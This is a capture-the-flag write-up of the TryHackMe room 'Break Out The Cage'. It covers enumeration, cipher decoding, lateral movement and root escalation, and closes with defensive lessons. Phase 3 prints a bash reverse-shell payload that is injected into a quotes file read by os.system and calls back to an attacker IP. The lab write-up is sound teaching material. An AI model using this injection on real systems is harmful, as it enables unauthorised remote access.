# Break Out The Cage

**Platform:** [TryHackMe — Break Out The Cage](https://tryhackme.com/room/breakoutthecage1/)

**Category:** Enumeration / Privilege Escalation

**Status:** Documented

![Break Out The Cage room banner and introduction on TryHackMe](./images/01-room-intro.png)

## Introduction & Objectives

> *"Help Cage bring back his acting career and investigate the nefarious goings on of his agent!"*

**Break Out The Cage** is a boot-to-root Linux challenge centered around Nicholas Cage, his son Weston, and his agent Sean Archer. The objective is to enumerate exposed services, decode hidden messages, gain an initial foothold, escalate privileges laterally and vertically to `root`, and answer the three room questions:

1. **What is Weston's password?**
2. **What's the user flag?**
3. **What's the root flag?**

![TryHackMe room task overview showing the three questions](./images/02-room-overview.png)

---

## Environment & Connection Setup

I connected to the TryHackMe lab network from my local Linux machine using **OpenVPN**. Throughout this write-up, `<TARGET_IP>` represents the assigned TryHackMe machine IP address, and `<ATTACKER_IP>` represents my local OpenVPN tunnel IP address.

---

## Tools Used

| Tool | Purpose |
| --- | --- |
| **Nmap** | Port scanning, service version detection, and default script enumeration. |
| **Gobuster** | Brute-forcing hidden web directories on the Apache HTTP server. |
| **FTP (`ftp`)** | Connecting to the anonymous FTP service to inspect exposed files. |
| **CyberChef** | Decoding Base64-encoded text retrieved from the FTP share. |
| **dCode Vigenère Cipher** | Automatically cracking and decrypting Vigenère-encrypted messages. |
| **OpenSSH (`ssh`)** | Authenticating to the target host as `weston`. |
| **Netcat (`nc`)** | Listening for incoming reverse-shell connections. |
| **Linux CLI utilities** | Standard enumeration and file inspection (`sudo -l`, `find`, `sed`, `getcap`, `cat`, `su`). |

---

## Phase 1: Reconnaissance & Enumeration

### 1.1 Port & Service Discovery (Nmap)

I started with an aggressive Nmap scan (`-sS -sV -Pn -A`) against `<TARGET_IP>` to identify open TCP ports, service versions, and default script output.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `nmap -sS -sV -Pn -A <TARGET_IP>` | Full service and OS enumeration | `-sS` performs a TCP SYN scan, `-sV` probes service versions, `-Pn` skips host discovery (treats host as up), and `-A` enables OS detection, version detection, script scanning, and traceroute. |

![Nmap scan output showing ports 21, 22, and 80 open](./images/03-nmap-scan.png)

The scan revealed three open ports:

- **21/tcp — FTP (`vsftpd 3.0.3`):** Anonymous FTP login is allowed (`FTP code 230`), and a file named `dad_tasks` (`396` bytes) is present in the root directory.
- **22/tcp — SSH (`OpenSSH 7.6p1`):** Ubuntu Linux SSH service.
- **80/tcp — HTTP (`Apache httpd 2.4.29`):** Serving a page titled *Nicholas Cage Stories*.

### 1.2 Web Enumeration

Opening `http://<TARGET_IP>/#` in the browser displayed a personal diary page titled **My Diary** by Nicholas Cage.

![Nicholas Cage personal diary web page on port 80](./images/04-web-page.png)

The page notes two useful details:
- His son **Weston** set up the website ("*always been good with technology since I paid for an MIT dropout to teach him*").
- His agent is allegedly on holiday in Hawaii.

Next, I ran **Gobuster** with the `common.txt` wordlist from SecLists to check for hidden directories.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `gobuster dir -u http://<TARGET_IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt` | Directory brute-forcing | `dir` selects directory/file enumeration mode, `-u` sets the target URL, and `-w` specifies the wordlist path. |

![Gobuster directory scan results](./images/05-directory-bruteforcing.png)

Gobuster discovered four directories returning `301` redirects: `/contracts/`, `/html/`, `/images/`, and `/scripts/`. Browsing to `/scripts/` showed directory listing enabled with five files (`CowardlyGoblin`, `ForgetfulThug`, `MeanLion`, `SelfishGhost`, `TactlessTiger`).

![Apache directory listing of /scripts/](./images/06-hidden-scripts-folder.png)

---

## Phase 2: Initial Access (FTP & Cipher Decoding)

### 2.1 Anonymous FTP Access

Returning to the Nmap finding on port 21, I connected to the FTP server using the `anonymous` account.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `ftp <TARGET_IP>` | Connect to FTP server | Logged in as `anonymous` with an empty password. |
| `ls -la` | List directory contents | Confirmed `dad_tasks` is readable (`-rw-r--r--`). |
| `less dad_tasks` | Read file contents | `cat` is not a valid interactive FTP client command (`?Invalid command`), so I used `less` to display the file directly. |

![Anonymous FTP login and reading dad_tasks](./images/07-anonymous-ftp-login.png)

The `dad_tasks` file contained a Base64-encoded string starting with `UWFwdyBFZWtjbC...`.

### 2.2 Decoding `dad_tasks` (Base64 + Vigenère)

I pasted the contents of `dad_tasks` into **CyberChef** using the **From Base64** recipe.

![CyberChef Base64 decoding revealing Vigenère ciphertext](./images/08-base64-decode-cyberchef.png)

The decoded output was still obfuscated:

```text
Qapw Eekcl - Pvr RMKP...XZW VWUR... TTI XEF... LAA ZRGQRO!!!!
Sfw. Kajnmb xsi owuowge
Faz. Tml fkfr qgseik ag oqeibx
...
```

Recognizing the letter patterns and punctuation preservation as a **Vigenère cipher**, I submitted the text to **dCode's Vigenère Cipher** automatic decryption tool (`www.dcode.fr/vigenere-cipher`).

![dCode Vigenère automatic decryption revealing Weston's tasks and password](./images/09-vigenere-decode-weston.png)

Using the automatically recovered key `NAMELESSTWO`, the plaintext revealed a list of tasks for Weston along with a fallback note containing **Weston's password** (`[REDACTED]`).

- **Answer 1 — Weston's password:** `[REDACTED]`

### 2.3 SSH Login as `weston`

With Weston's username and decoded password, I logged in over SSH.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `ssh weston@<TARGET_IP>` | Authenticate via SSH | Established an interactive shell as `weston` on `national-treasure` (Ubuntu 18.04.4 LTS). |

![SSH login as weston on national-treasure](./images/10-ssh-weston.png)

---

## Phase 3: Lateral Movement (`weston` → `cage`)

### 3.1 Observing Broadcast Messages & `sudo` Permissions

Shortly after logging in, I checked `weston`'s home directory (`ls -a`, `cat .bash_history`). While working, terminal broadcast (`wall`) messages from `cage@national-treasure` kept appearing with Nicholas Cage movie quotes.

![Broadcast message from cage@national-treasure appearing in SSH session](./images/11-ssh-broadcast-messages.png)

I checked what `sudo` privileges `weston` had using `sudo -l`.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `sudo -l` | List allowed `sudo` commands | Shows `weston` can run `(root) /usr/bin/bees`. |

![Output of sudo -l for weston](./images/12-weston-sudo-l.png)

I inspected `/usr/bin/bees` to see if it could be leveraged for privilege escalation.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `ls -l /usr/bin/bees` | Check file permissions | Owned by `root:root`, readable and executable (`-rwxr-xr-x`, 56 bytes). |
| `file /usr/bin/bees` | Identify file type | Confirmed it is a `Bourne-Again shell script`. |
| `/usr/bin/bees --help` | Test script behavior | Broadcasts `AHHHHHHH THEEEEE BEEEEESSSS!!!!!!!!` via `wall`; it does not accept arguments or escalate privileges. |

![Inspecting and testing /usr/bin/bees](./images/13-bees-script-test.png)

### 3.2 Exploiting `spread_the_quotes.py` via Command Injection

Because `cage` was periodically broadcasting quotes, I searched the filesystem for files belonging to group `cage`, checked `weston`'s group memberships, and inspected the discovered Python script.

| Command | Purpose | Explanation |
| --- | --- | --- |
| `find / -type f -group cage 2>/dev/null` | Find files owned by group `cage` | Suppresses permission-denied errors (`2>/dev/null`); revealed `/opt/.dads_scripts/spread_the_quotes.py` and `/opt/.dads_scripts/.files/.quotes`. |
| `id` | Check current user and groups | Confirmed `weston` is a member of group `1000(cage)`. |
| `ls -l /opt/.dads_scripts/.files/.quotes` | Check permissions on `.quotes` | `-rwxrw---- 1 cage cage` — writable by members of group `cage`. |
| `sed -n '1,20p' /opt/.dads_scripts/spread_the_quotes.py` | Read the Python script | Displays lines 1–20 of `spread_the_quotes.py`. |

![Finding cage-owned files and reading spread_the_quotes.py](./images/14-dads-scripts-enumeration.png)

The script `spread_the_quotes.py` reads lines from `.quotes`, picks one at random, and passes it directly to `os.system()`:

```python
lines = open("/opt/.dads_scripts/.files/.quotes").read().splitlines()
quote = random.choice(lines)
os.system("wall " + quote)
```

Because `os.system("wall " + quote)` passes the unsanitized line to `/bin/sh`, and `weston` has write access to `.quotes`, any shell command appended after a semicolon (`;`) will execute as `cage` when the scheduled job runs.

I overwrote `.quotes` with a Bash reverse-shell payload (running it a few times to ensure `.quotes` contained only the payload) and started a Netcat listener on port `4444`.

```bash
echo 'x; bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"; #' > /opt/.dads_scripts/.files/.quotes
```

![Injecting reverse shell payload into .quotes](./images/15-reverse-shell-injection.png)

After waiting roughly 3 minutes for the scheduled task to trigger, the Netcat listener (`nc -lvnp 4444`) caught an interactive shell as `cage`.

![Netcat listener receiving reverse shell as cage](./images/16-cage-reverse-shell.png)

---

## Phase 4: User Flag & Privilege Escalation (`cage` → `root`)

### 4.1 System Enumeration & User Flag

As `cage`, I checked SUID binaries, Linux file capabilities (`getcap -r / 2>/dev/null`), and `/etc/crontab` for any obvious privilege escalation vectors.

![Checking Linux capabilities and /etc/crontab as cage](./images/17-cage-capabilities-crontab.png)

Next, I listed `cage`'s home directory and found `email_backup/` (containing `email_1`, `email_2`, and `email_3`) alongside `Super_Duper_Checklist`.

![Listing /home/cage and email_backup](./images/18-cage-home-files.png)

Reading `Super_Duper_Checklist` (`cat Super_Duper_Checklist`) revealed the **user flag** on item 5.

- **Answer 2 — User flag:** `[REDACTED]`

![Reading Super_Duper_Checklist to obtain the user flag](./images/21-user-flag.png)

### 4.2 Decoding Sean's Note & Escalating to `root`

I then inspected `~/email_backup/email_3` (`cat ~/email_backup/email_3`), which was a message from Cage to Weston about a suspicious note left by his agent Sean Archer:

- Ciphertext: `haiinspsyanileph`
- Repeated hint in the email body: *"I wouldn't be able to FACE that!! ... get it Weston! FACE THAT!!!! ... Ahhh Face it... he's just odd."*

![Reading email_3 containing the Vigenère ciphertext and FACE hint](./images/19-email-3-vigenere.png)

Using **dCode's Vigenère Cipher** decoder on `haiinspsyanileph`, the key `FACE` decrypted the note to the `root` password (`[REDACTED]`).

![Decoding email_3 ciphertext with key FACE using dCode](./images/20-vigenere-decode-root.png)

I switched to the `root` user with `su root` using the decoded password and verified `uid=0(root)` with `id` and `whoami`.

![Switching to root with su root](./images/22-su-root.png)

Finally, I listed `/root/email_backup` and read `email_1` and `email_2` (`cat ~/email_backup/email_2`), which contained the **root flag**.

- **Answer 3 — Root flag:** `[REDACTED]`

![Reading /root/email_backup/email_2 to obtain the root flag](./images/23-root-flag.png)

---

## Lessons Learned

- **Anonymous FTP & Weak Obfuscation:** Exposing `dad_tasks` over anonymous FTP with only Base64 and a Vigenère cipher allowed trivial recovery of Weston's SSH credentials. Sensitive notes and credentials should never be stored on public shares or protected with classical ciphers.
- **OS Command Injection in Scheduled Scripts:** `spread_the_quotes.py` concatenated untrusted file contents directly into `os.system("wall " + quote)`. Combined with group-writable permissions on `.quotes`, this enabled lateral movement to `cage`. Applications should avoid shell invocation (`subprocess.run(["wall", quote])` without `shell=True`) and enforce least-privilege file permissions.
- **Credential Hygiene:** Storing clues and weakly encrypted `root` credentials inside user-accessible `email_backup` files enabled direct vertical privilege escalation via `su`.

---

## Conclusion

By enumerating anonymous FTP, decoding layered Base64 and Vigenère messages, exploiting an insecure `os.system()` call in `spread_the_quotes.py`, and decrypting Sean's note from `email_3`, I progressed from an unauthenticated external position to `weston`, laterally to `cage`, and finally to `root`, capturing all required flags.

---

## References

- [TryHackMe — Break Out The Cage](https://tryhackme.com/room/breakoutthecage1/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster Documentation](https://github.com/OJ/gobuster)
- [CyberChef — GCHQ](https://gchq.github.io/CyberChef/)
- [dCode — Vigenère Cipher Decoder](https://www.dcode.fr/vigenere-cipher)
- [OWASP — Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
